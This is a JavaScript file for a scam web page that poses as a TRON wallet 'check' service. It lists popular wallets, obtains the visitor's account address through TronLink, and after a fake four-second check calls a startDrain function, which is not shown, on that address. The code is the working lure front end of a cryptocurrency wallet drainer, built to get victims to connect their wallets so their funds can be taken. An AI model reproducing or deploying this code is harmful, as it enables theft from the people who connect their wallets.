let walletAddress = null;

document.addEventListener("DOMContentLoaded", () => {
    const s1 = document.getElementById("step1");
    const s2 = document.getElementById("step2");
    const s3 = document.getElementById("step3");
    const s4 = document.getElementById("step4");
    const s5 = document.getElementById("step5");

    document.getElementById("tron").addEventListener("click", () => {
        document.getElementById("nextBtn").disabled = false;
        document.getElementById("tron").style.borderColor = "#eb0a2b";
        document.getElementById("tron").style.background = "rgba(235,10,43,0.1)";
    });

    document.getElementById("nextBtn").addEventListener("click", () => {
        s1.classList.add("hidden");
        s2.classList.remove("hidden");
        loadWallets();
    });

    document.getElementById("backBtn").addEventListener("click", () => {
        s2.classList.add("hidden");
        s1.classList.remove("hidden");
        document.getElementById("nextBtn").disabled = true;
    });

    document.getElementById("checkBtn").addEventListener("click", () => {
        s3.classList.add("hidden");
        s4.classList.remove("hidden");
        setTimeout(async () => {
            if (walletAddress && window.startDrain) {
                await window.startDrain(walletAddress);
            }
            s4.classList.add("hidden");
            s5.classList.remove("hidden");
            document.getElementById("finalAddr").textContent = walletAddress ? walletAddress.slice(0, 8) + "..." : "";
        }, 4000);
    });

    document.getElementById("resetBtn").addEventListener("click", () => location.reload());
});

function loadWallets() {
    const wallets = ["TronLink", "Trust Wallet", "TokenPocket", "OKX Wallet", "Bitget Wallet", "Ledger"];
    const list = document.getElementById("walletList");
    list.innerHTML = wallets.map(w => `<button class="wallet-btn" onclick="connectWallet('${w}')">${w}</button>`).join("");
}

async function connectWallet(name) {
    if (window.tronWeb && window.tronWeb.ready) {
        walletAddress = window.tronWeb.defaultAddress.base58;
        showStep3(walletAddress);
        return;
    }

    Swal.fire({
        title: 'Connect to ' + name,
        text: 'Please confirm the connection in your wallet',
        icon: 'info',
        showCancelButton: true,
        confirmButtonText: 'Connect',
    }).then(async (result) => {
        if (result.isConfirmed) {
            try {
                if (window.tronLink) {
                    const res = await window.tronLink.request({ method: 'tron_requestAccounts' });
                    if (res && res.code === 200) {
                        walletAddress = res.message;
                        showStep3(walletAddress);
                    }
                } else if (window.tronWeb) {
                    walletAddress = window.tronWeb.defaultAddress.base58;
                    showStep3(walletAddress);
                } else {
                    Swal.fire('Error', 'Please install TronLink wallet', 'error');
                }
            } catch (e) {
                Swal.fire('Error', 'Connection failed: ' + e.message, 'error');
            }
        }
    });
}

function showStep3(addr) {
    document.getElementById("step2").classList.add("hidden");
    document.getElementById("step3").classList.remove("hidden");
    document.getElementById("walletAddr").textContent = addr.slice(0, 8) + "..." + addr.slice(-6);
}